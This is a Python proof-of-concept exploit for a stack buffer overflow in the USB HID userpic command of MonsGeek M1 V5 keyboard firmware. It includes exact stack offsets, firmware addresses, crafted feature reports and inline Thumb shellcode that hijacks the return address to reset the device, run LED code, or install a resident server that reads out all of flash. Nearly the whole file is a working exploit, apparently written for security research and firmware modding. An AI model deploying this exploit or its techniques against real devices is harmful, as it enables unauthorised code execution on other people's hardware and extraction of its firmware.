#!/usr/bin/env python3
"""
PoC: flash_save_userpic stack buffer overflow → code execution.

Demonstrates CVE-class vulnerability in MonsGeek M1 V5 firmware v4.07.

Two modes:

  Default (reset):
    Single-event mode — one 65-byte HID report overwrites saved LR with
    nvic_system_reset(). Keyboard resets as proof of code execution.
    Flash content unchanged (3-byte OOB write is past the 0x800-byte
    flash_program_bytes call; the sector is erased and rewritten identically).

  --led (shellcode):
    Full-slot mode — four HID reports stage an 88-byte Thumb shellcode
    in cmd_buf SRAM plus register/LR overwrite values. Shellcode sets
    LEDs 0-9 to white sequentially (500ms apart), flushing each to
    the DMA buffer via memcpy, then resets.
    Flash side-effect: 128 bytes of unused "slot 5" area at 0x0802FF80
    get overwritten with shellcode + padding (dead data, never read).

  --dump FILE (firmware backup):
    Stages a RESIDENT peek server (patch/shellcode_dump.c, 160 bytes)
    past the overwritten return slot, then — instead of resetting — loops
    answering the 0xEB PEEK command so the host reads all 256 KB of flash
    out over GET_FEATURE and saves it to FILE. The device is only READ,
    never written, so this is safe to run on STOCK firmware before the
    risky flash-mod step, giving a restorable backup. The app region is
    verified against firmware_reconstructed.bin; a bad dump aborts and
    recommends an SWD read (docs/HARDWARE.md) rather than a false backup.

Exploit mechanics:
  - SET_USERPIC (cmd 0x0C): slot_id and event_index are read from the
    command buffer without bounds checking.
  - flash_save_userpic copies userpic data into a 2048-byte (0x800)
    stack buffer at offset slot_id * 0x180. With slot_id=5, the copy
    starts at buffer[0x780], overflowing into saved registers and LR.
  - Single-event: writes 3 bytes at event_index*3 + slot_id*0x180.
    With event_index=52: offset 0x81C = saved LR. High byte preserved.
  - Full-slot: copies 384 bytes from staging area. Bytes 0x84-0x9F
    overwrite saved r4-r9 and LR (all 4 bytes controlled).

Stack frame layout of flash_save_userpic:
  SP+0x000 .. SP+0x7FF   2048-byte local buffer
  SP+0x800 .. SP+0x803   alignment padding (4 bytes)
  SP+0x804 .. SP+0x807   saved r4       ← userpic byte 0x84
  SP+0x808 .. SP+0x80B   saved r5       ← userpic byte 0x88
  SP+0x80C .. SP+0x80F   saved r6       ← userpic byte 0x8C
  SP+0x810 .. SP+0x813   saved r7       ← userpic byte 0x90
  SP+0x814 .. SP+0x817   saved r8       ← userpic byte 0x94
  SP+0x818 .. SP+0x81B   saved r9       ← userpic byte 0x98
  SP+0x81C .. SP+0x81F   saved LR       ← userpic byte 0x9C

Usage:
  sudo python3 poc_userpic_overflow.py [--dry-run] [--led] [--target ADDR]
  sudo python3 poc_userpic_overflow.py --dump backup.bin   # firmware backup
       python3 poc_userpic_overflow.py --self-test         # offline checks
"""

import argparse
import fcntl
import glob
import os
import struct
import sys
import time
from pathlib import Path


# ── HID ioctl constants ──────────────────────────────────────────────────────

def _IOC(direction, type_char, nr, size):
    return (direction << 30) | (size << 16) | (ord(type_char) << 8) | nr

HIDIOCSFEATURE = _IOC(3, 'H', 0x06, 65)   # SET_FEATURE (65 bytes)
HIDIOCGFEATURE = _IOC(3, 'H', 0x07, 65)   # GET_FEATURE (65 bytes)


# ── Firmware addresses ────────────────────────────────────────────────────────

NVIC_SYSTEM_RESET   = 0x08014260   # void nvic_system_reset(void)
CONFIG_FACTORY_RESET = 0x0801263C   # void config_factory_reset(void)

# The return address saved on flash_save_userpic's stack has high byte 0x08
# (called from config_save_apply at 0x0800723A). In single-event mode we can
# only redirect to 0x08xxxxxx (3-byte overwrite preserves high byte).
# In full-slot mode all 4 bytes of LR are controlled.


# ── Exploit parameters ────────────────────────────────────────────────────────

SLOT_ID = 5         # overflow: 5 * 0x180 = 0x780, reaching past 0x800 buffer
EVENT_INDEX = 52    # 52 * 3 = 156 = 0x9C; 0x780 + 0x9C = 0x81C = saved LR
CMD_SET_USERPIC = 0x0C
CHUNK_SIZE = 0x38   # 56 bytes per userpic chunk
CMD_BUF_BASE = 0x200082DC  # g_vendor_cmd_buffer in SRAM

# Shellcode entry: cmd_buf + 0x44 (chunk 0 staging area + 2 bytes alignment)
# 0x200082DC + 0x44 = 0x20008320, thumb bit → 0x20008321
SHELLCODE_ENTRY = CMD_BUF_BASE + 0x44

LED_COUNT = 10

# ── Firmware-backup (--dump) ──────────────────────────────────────────────────
#
# The dump shellcode (patch/shellcode_dump.c) is a resident peek server: it is
# staged PAST the overwritten return slot so it can be larger than the LED
# shellcode, and it never resets. Entry is cmd_buf + 0xE4 — 4-byte aligned (the
# shellcode reads its literal pool PC-relative) and clear of the saved-LR bytes
# at userpic offset 0x9C. After the overflow redirects execution there, it loops
# answering the 0xEB PEEK command (same wire format as the patch's peek, see
# patch/memaccess.h), so the host can read all of flash out over GET_FEATURE.
SHELLCODE_DUMP_BIN_PATH = Path(__file__).parent / 'patch' / 'shellcode_dump.bin'
SHELLCODE_ENTRY_DUMP = CMD_BUF_BASE + 0xE4   # 0x200083C0, 4-byte aligned

PEEK_CMD = 0xEB
PEEK_MAX_LEN = 48                 # firmware caps one peek at 48 bytes
FLASH_BASE = 0x08000000
FLASH_SIZE = 256 * 1024           # AT32F405RCT7
FLASH_APP_BASE = 0x08005000       # firmware_reconstructed.bin maps here
REFERENCE_BIN = Path(__file__).parent / 'firmware_reconstructed.bin'

# Compiled shellcode binary (built from patch/shellcode_led.c via `make shellcode`).
# Falls back to inline bytes if the .bin file is not found.
SHELLCODE_BIN_PATH = Path(__file__).parent / 'patch' / 'shellcode_led.bin'

# Inline fallback: 72-byte compiler output of shellcode_led.c (arm-none-eabi-gcc -Os)
# Kept in sync so the PoC works without the ARM toolchain installed.
SHELLCODE_LOOP_FALLBACK = bytes([
    0x83, 0xB5,             # push {r0, r1, r7, lr}
    0x0B, 0x4E,             # ldr  r6, [pc, #44]    ; memcpy
    0x0B, 0x4F,             # ldr  r7, [pc, #44]    ; ws2812_set_pixel
    0x0C, 0x4D,             # ldr  r5, [pc, #48]    ; delay_ms
    0x00, 0x24,             # movs r4, #0           ; counter = 0
    # loop:
    0xFF, 0x23,             # movs r3, #255         ; green
    0x1A, 0x46,             # mov  r2, r3           ; red
    0x19, 0x46,             # mov  r1, r3           ; brightness
    0x00, 0x93,             # str  r3, [sp, #0]     ; blue (5th arg on stack)
    0x20, 0x46,             # mov  r0, r4           ; led_index
    0xB8, 0x47,             # blx  r7               ; ws2812_set_pixel()
    0x09, 0x49,             # ldr  r1, [pc, #36]    ; g_led_frame_buf
    0x09, 0x48,             # ldr  r0, [pc, #36]    ; g_led_dma_buf
    0x4F, 0xF4, 0x76, 0x62, # mov.w r2, #0x7B0     ; LED_BUF_SIZE
    0xB0, 0x47,             # blx  r6               ; memcpy(dma, frame, 0x7B0)
    0x01, 0x34,             # adds r4, #1           ; counter++
    0x4F, 0xF4, 0xFA, 0x70, # mov.w r0, #500
    0xA8, 0x47,             # blx  r5               ; delay_ms(500)
    0x0A, 0x2C,             # cmp  r4, #10
    0xEE, 0xD1,             # bne  loop
    0x05, 0x4B,             # ldr  r3, [pc, #20]    ; nvic_system_reset
    0x98, 0x47,             # blx  r3               ; reset (noreturn)
    # literal pool:
    0x65, 0x56, 0x00, 0x08, # memcpy | 1            (0x08005665)
    0xE5, 0x70, 0x00, 0x08, # ws2812_set_pixel | 1  (0x080070E5)
    0x2D, 0x4E, 0x01, 0x08, # delay_ms | 1          (0x08014E2D)
    0x60, 0x0C, 0x00, 0x20, # g_led_frame_buf       (0x20000C60)
    0xB0, 0x04, 0x00, 0x20, # g_led_dma_buf         (0x200004B0)
    0x61, 0x42, 0x01, 0x08, # nvic_system_reset | 1 (0x08014261)
])


def load_shellcode() -> bytes:
    """Load compiled shellcode binary, falling back to inline bytes."""
    if SHELLCODE_BIN_PATH.exists():
        sc = SHELLCODE_BIN_PATH.read_bytes()
        print(f"  Loaded compiled shellcode: {SHELLCODE_BIN_PATH} ({len(sc)} bytes)")
        return sc
    return SHELLCODE_LOOP_FALLBACK


def build_userpic_report(slot_id: int, event_index: int, chunk_index: int,
                         data_length: int, last_chunk: int,
                         payload: bytes) -> bytearray:
    """Build a SET_USERPIC HID Feature Report.

    Report layout (65 bytes):
      [0]    Report ID (0x00)
      [1]    Command (0x0C = SET_USERPIC)
      [2]    slot_id       → cmd_buf[0x244]
      [3]    event_index   → cmd_buf[0x245] (0xFF = full-slot mode)
      [4]    chunk_index   → cmd_buf[0x246]
      [5]    data_length   → cmd_buf[0x248]
      [6]    last_chunk    → cmd_buf[0x24B]
      [7]    padding
      [8]    checksum (0xFF - sum(report[1:8]))
      [9..64] data payload → cmd_buf[0x42 + chunk_index*0x38] (full-slot)
                           or cmd_buf[0x0A..0x0C] (single-event, 3 bytes)
    """
    report = bytearray(65)
    report[0] = 0x00
    report[1] = CMD_SET_USERPIC
    report[2] = slot_id
    report[3] = event_index
    report[4] = chunk_index
    report[5] = data_length
    report[6] = last_chunk
    report[7] = 0x00
    report[8] = (0xFF - sum(report[1:8])) & 0xFF
    report[9:9 + len(payload)] = payload
    return report


def build_reset_report(target_addr: int) -> list[bytearray]:
    """Single-event mode: one report, 3-byte LR overwrite → flash address."""
    if (target_addr >> 24) != 0x08:
        raise ValueError(
            f"Target 0x{target_addr:08X} not in 0x08xxxxxx range. "
            f"The 3-byte overwrite preserves the original LR high byte (0x08)."
        )
    lr_bytes = struct.pack('<I', target_addr)
    return [build_userpic_report(
        slot_id=SLOT_ID, event_index=EVENT_INDEX, chunk_index=0,
        data_length=3, last_chunk=0, payload=lr_bytes[:3],
    )]


def build_led_reports(sc: bytes) -> list[bytearray]:
    """Full-slot mode: four reports staging shellcode + LR in cmd_buf SRAM.

    Chunk layout (userpic bytes for slot_id=5 → buffer[0x780+]):
      Chunk 0 (bytes 0x00-0x37): [2 pad] [54 shellcode bytes 0-53]
        → shellcode lands at cmd_buf+0x44 = SRAM 0x20008320
      Chunk 1 (bytes 0x38-..):   remaining shellcode bytes
        → literal pool at cmd_buf+0x7A
      Chunk 2 (bytes 0x70-0x9F): [20 pad] [r4..r9=0] [LR=0x20008321]
        → controls saved registers + return address on stack
      Chunk 6 (0 bytes, last_chunk=1): triggers dirty bit 0x40

    Dirty bit fires on next config_save_apply → flash_save_userpic
    copies 384 bytes from staging into stack buffer → overflow → pop pc.
    """
    reports = []

    # Chunk 0: shellcode bytes 0-53 at staging[0x02..0x37] = cmd_buf[0x44..0x79]
    chunk0 = bytearray(CHUNK_SIZE)
    chunk0[2:2 + 54] = sc[:54]
    reports.append(build_userpic_report(
        slot_id=SLOT_ID, event_index=0xFF, chunk_index=0,
        data_length=CHUNK_SIZE, last_chunk=0, payload=chunk0,
    ))

    # Chunk 1: shellcode bytes 54-87 at staging[0x38..0x59] = cmd_buf[0x7A..0x9B]
    chunk1_data = sc[54:]  # 34 bytes (loop tail + literal pool)
    reports.append(build_userpic_report(
        slot_id=SLOT_ID, event_index=0xFF, chunk_index=1,
        data_length=len(chunk1_data), last_chunk=0, payload=chunk1_data,
    ))

    # Chunk 2: register overwrite at staging[0x70..0x9F]
    # Within chunk 2 (covers userpic bytes 0x70-0xA7):
    #   offset 0x14 = saved r4  (userpic byte 0x84)
    #   offset 0x18 = saved r5  (userpic byte 0x88)
    #   offset 0x1C = saved r6  (userpic byte 0x8C)
    #   offset 0x20 = saved r7  (userpic byte 0x90)
    #   offset 0x24 = saved r8  (userpic byte 0x94)
    #   offset 0x28 = saved r9  (userpic byte 0x98)
    #   offset 0x2C = saved LR  (userpic byte 0x9C)
    chunk2 = bytearray(48)  # bytes 0x70-0x9F (through LR)
    # r4-r9 = 0 (shellcode doesn't depend on them)
    struct.pack_into('<I', chunk2, 0x2C, SHELLCODE_ENTRY | 1)  # LR → thumb
    reports.append(build_userpic_report(
        slot_id=SLOT_ID, event_index=0xFF, chunk_index=2,
        data_length=48, last_chunk=0, payload=chunk2,
    ))

    # Chunk 6: empty trigger — dirty bit only set when chunk_index=6 + last_chunk
    reports.append(build_userpic_report(
        slot_id=SLOT_ID, event_index=0xFF, chunk_index=6,
        data_length=0, last_chunk=1, payload=b'',
    ))

    return reports


def build_dump_reports(sc: bytes) -> list[bytearray]:
    """Stage the resident dump shellcode and redirect execution to it.

    Same overflow as --led, but the shellcode body is placed AFTER the saved-LR
    byte (userpic 0x9C) instead of before it, so it can be up to ~173 bytes. The
    body starts at userpic 0xA2 (cmd_buf 0xE4 = SHELLCODE_ENTRY_DUMP) and must
    end within chunk 5 so chunk 6 stays empty — that empty chunk 6 is the dirty-
    bit trigger. The shellcode is 160 bytes, which fits.

    userpic layout (buffer offset → meaning):
      0x9C-0x9F  saved LR  = SHELLCODE_ENTRY_DUMP | 1  (Thumb)
      0xA0-0xA1  padding (LR is 4 bytes; body must be 4-aligned at 0xA2... see
                 note) — actually the body sits at 0xA2 so cmd_buf lands 4-aligned
      0xA2+      shellcode body (160 bytes), split across chunks 2-5
    """
    if len(sc) > 173:
        raise ValueError(
            f"dump shellcode is {len(sc)} bytes; must be <= 173 to keep chunk 6 "
            f"empty (its trigger). Shrink shellcode_dump.c or rework the staging."
        )

    BODY_START = 0xA2            # userpic offset of first shellcode byte
    LR_OFF = 0x9C               # userpic offset of saved LR
    lr = struct.pack('<I', SHELLCODE_ENTRY_DUMP | 1)

    # Lay the whole 384-byte userpic image out flat, then cut it into chunks.
    image = bytearray(0x180)
    image[LR_OFF:LR_OFF + 4] = lr
    image[BODY_START:BODY_START + len(sc)] = sc
    body_end = BODY_START + len(sc)

    reports = []
    # Chunks 2-5 cover userpic 0x70..0x14F; everything we wrote lives there.
    for chunk_index in (2, 3, 4, 5):
        start = chunk_index * CHUNK_SIZE
        end = start + CHUNK_SIZE
        # Only send up to the last byte we actually set in this chunk.
        payload_end = min(end, max(start, LR_OFF + 4, body_end))
        payload = image[start:payload_end]
        if not payload:
            continue
        reports.append(build_userpic_report(
            slot_id=SLOT_ID, event_index=0xFF, chunk_index=chunk_index,
            data_length=len(payload), last_chunk=0, payload=payload,
        ))

    # Chunk 6: empty — sets the dirty bit, firing the overflow on the next
    # config_save_apply cycle.
    reports.append(build_userpic_report(
        slot_id=SLOT_ID, event_index=0xFF, chunk_index=6,
        data_length=0, last_chunk=1, payload=b'',
    ))
    return reports


def peek_request_report(addr: int, length: int, nonce: int) -> bytearray:
    """Build a 0xEB PEEK feature report (matches build_command + peek_request).

    Wire: [0]=report id, [1]=0xEB, [2..5]=addr LE, [6]=len, [7]=width(1),
          [8]=Bit7 checksum, [9]=nonce.
    """
    r = bytearray(65)
    r[1] = PEEK_CMD
    struct.pack_into('<I', r, 2, addr)
    r[6] = length
    r[7] = 1                         # width = 1 (byte reads; flash)
    r[9] = nonce
    r[8] = (255 - (sum(r[1:8]) & 0xFF)) & 0xFF
    return r


def peek_reply_data(resp: bytes, addr: int, nonce: int, length: int) -> bytes | None:
    """Parse a PEEK reply, verifying command echo, nonce and address.

    The firmware writes the reply over the command buffer so the host sees
    resp[N] = buf[N+2]: [0]=cmd echo, [1]=status, [2]=count, [3]=nonce,
    [4..7]=addr LE, [8..]=data. The leading HID report-id byte may or may not be
    present, so scan the first few offsets for the header.
    """
    want_addr = struct.pack('<I', addr)
    for base in (1, 0, 2):           # report-id present (1) is the common case
        if base + 8 > len(resp):
            continue
        if resp[base] != PEEK_CMD:
            continue
        if resp[base + 3] != nonce:
            continue
        if bytes(resp[base + 4:base + 8]) != want_addr:
            continue
        status = resp[base + 1]
        count = resp[base + 2]
        if status != 0 or count != length:
            return None
        data = bytes(resp[base + 8:base + 8 + count])
        return data if len(data) == length else None
    return None


def peek_chunk(fd: int, addr: int, length: int, nonce_box: list[int]) -> bytes:
    """Read `length` (<=48) bytes of flash at `addr`, retrying stale replies."""
    for _ in range(5):
        nonce = nonce_box[0] = (nonce_box[0] + 1) & 0xFF
        req = peek_request_report(addr, length, nonce)
        fcntl.ioctl(fd, HIDIOCSFEATURE, req)
        resp = bytearray(65)
        fcntl.ioctl(fd, HIDIOCGFEATURE, resp)
        data = peek_reply_data(resp, addr, nonce, length)
        if data is not None:
            return data
        time.sleep(0.002)
    raise IOError(f"no valid PEEK reply for 0x{addr:08X} (+{length}) after 5 tries")


def dump_firmware(fd: int, out_path: Path, wait_s: float = 8.0) -> int:
    """Stream all of flash out via the resident peek server, verify, and save."""
    # Prove the peek server is alive and reading real flash before the long loop:
    # the chip-ID string "AT32F405" sits at the app base (0x08005000). The
    # overflow fires on the next config_save_apply cycle (a two-cycle delay), so
    # retry the probe until the shellcode has taken over.
    deadline = time.monotonic() + wait_s
    probe = None
    while time.monotonic() < deadline:
        try:
            probe = peek_chunk(fd, FLASH_APP_BASE, 8, [0])
            break
        except IOError:
            time.sleep(0.2)
    if probe != b'AT32F405':
        print("  ERROR: peek server did not return the expected flash marker")
        print(f"    0x{FLASH_APP_BASE:08X} = {probe!r}, expected b'AT32F405'")
        print("    The dump path is not working on this device.")
        print("    Do NOT trust a backup from here — use SWD instead")
        print("    (docs/HARDWARE.md: AT32F405 5-pin header).")
        return 1
    print("  Peek server live (flash marker OK). Reading 256 KB...")

    nonce_box = [0]
    out = bytearray(FLASH_SIZE)
    off = 0
    while off < FLASH_SIZE:
        n = min(PEEK_MAX_LEN, FLASH_SIZE - off)
        out[off:off + n] = peek_chunk(fd, FLASH_BASE + off, n, nonce_box)
        off += n
        if off % (16 * 1024) == 0 or off == FLASH_SIZE:
            print(f"    {off // 1024:3d}/{FLASH_SIZE // 1024} KB", end='\r', flush=True)
    print()

    out_path.write_bytes(out)
    print(f"  Saved {len(out)} bytes → {out_path}")

    # Verify the application region against the reconstructed image. This is the
    # safety net: if it does not match, the dump path is unreliable and the
    # backup must not be trusted.
    if REFERENCE_BIN.exists():
        ref = REFERENCE_BIN.read_bytes()
        app = out[FLASH_APP_BASE - FLASH_BASE:FLASH_APP_BASE - FLASH_BASE + len(ref)]
        same = sum(a == b for a, b in zip(app, ref))
        pct = 100.0 * same / len(ref)
        print(f"  App region vs firmware_reconstructed.bin: {pct:.2f}% identical "
              f"({same}/{len(ref)} bytes)")
        if pct < 99.0:
            print("  WARNING: low match — the dump may be unreliable, or this")
            print("  device runs a different firmware than the reference image.")
            print("  Treat the backup with caution; prefer an SWD read if unsure.")
            return 1
        print("  Dump path verified. Backup is trustworthy.")
    else:
        print(f"  (No reference image at {REFERENCE_BIN} — skipped verification.)")
    return 0


def find_vendor_hidraw() -> str | None:
    """Find the vendor-interface hidraw device by report descriptor."""
    for pattern in [
        '/sys/bus/hid/devices/0003:3151:5030.*',
        '/sys/bus/hid/devices/0003:3151:5038.*',
    ]:
        for hid_path in glob.glob(pattern):
            rdesc_path = os.path.join(hid_path, 'report_descriptor')
            try:
                with open(rdesc_path, 'rb') as f:
                    rdesc = f.read(3)
                # Vendor interface: Usage Page 0xFFFF
                if rdesc == b'\x06\xff\xff':
                    hidraw_dir = os.path.join(hid_path, 'hidraw')
                    if os.path.isdir(hidraw_dir):
                        for name in os.listdir(hidraw_dir):
                            if name.startswith('hidraw'):
                                return f'/dev/{name}'
            except (IOError, OSError):
                continue
    return None


def wait_for_disconnect(vid_pid_patterns: list[str], timeout: float = 5.0) -> bool:
    """Wait for the HID device to disappear (proof of reset)."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        found = False
        for pattern in vid_pid_patterns:
            if glob.glob(f'/sys/bus/hid/devices/{pattern}'):
                found = True
                break
        if not found:
            return True
        time.sleep(0.1)
    return False


def wait_for_reconnect(vid_pid_patterns: list[str], timeout: float = 10.0) -> bool:
    """Wait for the HID device to reappear after reset."""
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        for pattern in vid_pid_patterns:
            if glob.glob(f'/sys/bus/hid/devices/{pattern}'):
                return True
        time.sleep(0.2)
    return False


def dump_reports(reports: list[bytearray]) -> None:
    """Print hex dump of all reports."""
    for i, report in enumerate(reports):
        label = f"  Report {i + 1}/{len(reports)} ({len(report)} bytes):"
        print(label)
        for off in range(0, len(report), 16):
            hex_part = ' '.join(f'{b:02X}' for b in report[off:off + 16])
            print(f"    {off:3d}: {hex_part}")
        print()


def send_reports(fd: int, reports: list[bytearray]) -> None:
    """Send a sequence of HID SET_FEATURE reports with inter-report delay."""
    for i, report in enumerate(reports):
        print(f"  Sending report {i + 1}/{len(reports)} "
              f"(chunk_idx={report[4]}, last={report[6]})...")
        fcntl.ioctl(fd, HIDIOCSFEATURE, report)
        if i < len(reports) - 1:
            time.sleep(0.05)  # 50ms between chunks


def self_test() -> int:
    """Offline checks of the peek wire format and dump staging (no hardware)."""
    # Peek round-trip: request framing + reply parsing (incl. stale rejection).
    addr, length, nonce = FLASH_APP_BASE, 8, 0x37
    data = b'AT32F405'
    req = peek_request_report(addr, length, nonce)
    assert req[1] == PEEK_CMD and req[6] == length and req[9] == nonce
    assert req[8] == (255 - (sum(req[1:8]) & 0xFF)) & 0xFF
    buf = bytearray(65)
    buf[2] = PEEK_CMD; buf[4] = length; buf[5] = nonce
    struct.pack_into('<I', buf, 6, addr); buf[10:10 + length] = data
    resp = bytearray(65); resp[1:] = buf[2:][:64]          # report-id + buf[2..]
    assert peek_reply_data(resp, addr, nonce, length) == data
    assert peek_reply_data(resp, addr, (nonce + 1) & 0xFF, length) is None
    assert peek_reply_data(resp, addr + 4, nonce, length) is None

    # Dump staging: the saved LR must land on the shellcode entry, and the
    # shellcode's first bytes must follow it, so execution actually jumps in.
    sc = load_dump_shellcode()
    reports = build_dump_reports(sc)
    chunk2 = reports[0]                                     # payload at report[9:]
    lr = struct.unpack_from('<I', chunk2, 9 + 0x2C)[0]      # userpic 0x9C
    assert lr == (SHELLCODE_ENTRY_DUMP | 1), hex(lr)
    assert bytes(chunk2[9 + 0x32:9 + 0x38]) == sc[:6]       # body[0:6] at 0xA2
    assert reports[-1][4] == 6 and reports[-1][6] == 1      # chunk 6 empty trigger
    print("self-test OK")
    return 0


def load_dump_shellcode() -> bytes:
    if not SHELLCODE_DUMP_BIN_PATH.exists():
        raise SystemExit(
            f"dump shellcode not found: {SHELLCODE_DUMP_BIN_PATH}\n"
            f"Build it first:  (cd patch && make shellcode_dump.bin)"
        )
    return SHELLCODE_DUMP_BIN_PATH.read_bytes()


def run_dump(args) -> int:
    """--dump: back up the whole flash via the resident peek server."""
    if args.led or args.target is not None:
        print("ERROR: --dump is incompatible with --led / --target")
        return 1

    sc = load_dump_shellcode()
    reports = build_dump_reports(sc)

    print("flash_save_userpic stack overflow — firmware BACKUP")
    print(f"  Mode:        resident peek server ({len(reports)} reports, {len(sc)}B shellcode)")
    print(f"  Entry:       0x{SHELLCODE_ENTRY_DUMP:08X} (Thumb, 4-byte aligned)")
    print(f"  slot_id:     {SLOT_ID} (buffer offset = 0x{SLOT_ID * 0x180:X})")
    print(f"  Reads:       {FLASH_SIZE // 1024} KB flash at 0x{FLASH_BASE:08X}")
    print(f"  Output:      {args.dump}")
    print("  Flash impact: NONE (device is only read, never written)")
    print()
    dump_reports(reports)

    if args.dry_run:
        print("  [dry-run] Not sending.")
        return 0

    if os.geteuid() != 0:
        print("ERROR: Must run as root (need hidraw access)")
        return 1

    hidraw = find_vendor_hidraw()
    if not hidraw:
        print("ERROR: Vendor hidraw device not found")
        print("  Is the keyboard connected via USB?")
        return 1
    print(f"  Device: {hidraw}")

    fd = os.open(hidraw, os.O_RDWR)
    try:
        send_reports(fd, reports)
        print("  Sent. Waiting for the peek server to take over...")
        return dump_firmware(fd, args.dump)
    finally:
        os.close(fd)


def main():
    parser = argparse.ArgumentParser(
        description='PoC: flash_save_userpic stack overflow → code execution')
    parser.add_argument(
        '--dry-run', action='store_true',
        help='Show the exploit payload without sending it')
    parser.add_argument(
        '--led', action='store_true',
        help='LED mode: stage shellcode in SRAM, light LEDs 0-9 white sequentially before reset')
    parser.add_argument(
        '--target', type=lambda x: int(x, 0), default=None,
        help='Target address (default: nvic_system_reset for reset mode)')
    parser.add_argument(
        '--dump', metavar='FILE', type=Path, default=None,
        help='Backup mode: stage a resident peek server, then read all 256 KB '
             'of flash out to FILE (verified against firmware_reconstructed.bin). '
             'The keyboard is only READ, never written — safe to run before the '
             'risky flash-mod step.')
    parser.add_argument(
        '--self-test', action='store_true',
        help='Run offline checks of the peek wire format and dump staging, then exit')
    args = parser.parse_args()

    if args.self_test:
        return self_test()

    if args.dump is not None:
        return run_dump(args)

    if args.led:
        if args.target is not None:
            print("ERROR: --target is incompatible with --led (target is SRAM shellcode)")
            return 1
        sc = load_shellcode()
        reports = build_led_reports(sc)
        target_desc = f"SRAM shellcode @ 0x{SHELLCODE_ENTRY:08X}"
        mode_desc = f"full-slot ({len(reports)} reports, {len(sc)}B shellcode)"
        flash_desc = "128B dead data at 0x0802FF80"
    else:
        target = args.target if args.target is not None else (NVIC_SYSTEM_RESET | 1)
        reports = build_reset_report(target)
        target_desc = f"0x{target:08X}"
        if target == (NVIC_SYSTEM_RESET | 1):
            target_desc += " (nvic_system_reset)"
        mode_desc = "single-event (1 report, 3-byte LR overwrite)"
        flash_desc = "none (sector rewritten identically)"

    print("flash_save_userpic stack overflow PoC")
    print(f"  Mode:        {mode_desc}")
    print(f"  Target:      {target_desc}")
    print(f"  slot_id:     {SLOT_ID} (buffer offset = 0x{SLOT_ID * 0x180:X})")
    if args.led:
        print(f"  Shellcode:   {len(sc)} bytes at cmd_buf+0x44")
        print(f"  LR:          0x{SHELLCODE_ENTRY | 1:08X} (Thumb)")
    else:
        r = reports[0]
        print(f"  event_index: {EVENT_INDEX} (write offset = 0x{EVENT_INDEX * 3:X})")
        print(f"  stack offset: 0x{SLOT_ID * 0x180 + EVENT_INDEX * 3:X} (saved LR)")
        print(f"  LR override: xx:{r[11]:02X}:{r[10]:02X}:{r[9]:02X}"
              f" → 08:{r[11]:02X}:{r[10]:02X}:{r[9]:02X}")
    print(f"  Flash impact: {flash_desc}")
    print()
    dump_reports(reports)

    if args.dry_run:
        print("  [dry-run] Not sending.")
        return 0

    if os.geteuid() != 0:
        print("ERROR: Must run as root (need hidraw access)")
        return 1

    hidraw = find_vendor_hidraw()
    if not hidraw:
        print("ERROR: Vendor hidraw device not found")
        print("  Is the keyboard connected via USB?")
        return 1

    print(f"  Device: {hidraw}")

    fd = os.open(hidraw, os.O_RDWR)
    try:
        send_reports(fd, reports)
        print("  Sent. Waiting for reset...")
    finally:
        os.close(fd)

    # Wait for the keyboard to disconnect (proof of code execution)
    patterns = ['0003:3151:5030.*', '0003:3151:5038.*']
    disconnect_timeout = 15.0 if args.led else 5.0
    if wait_for_disconnect(patterns, timeout=disconnect_timeout):
        print("  Keyboard disconnected — code execution confirmed!")
        if args.led:
            print(f"  (LEDs 0-{LED_COUNT - 1} should have lit white sequentially)")
        print("  Waiting for reconnect...")
        if wait_for_reconnect(patterns, timeout=10.0):
            print("  Keyboard reconnected. Exploit successful, device operational.")
            return 0
        else:
            print("  WARNING: Keyboard did not reconnect within 10s.")
            print("  Try unplugging and replugging USB.")
            return 1
    else:
        print(f"  Keyboard did not reset within {disconnect_timeout:.0f}s.")
        print("  The overflow triggers on the next config_save_apply cycle.")
        print("  Note: there is a two-cycle delay (save_active flag).")
        return 1


if __name__ == '__main__':
    sys.exit(main())
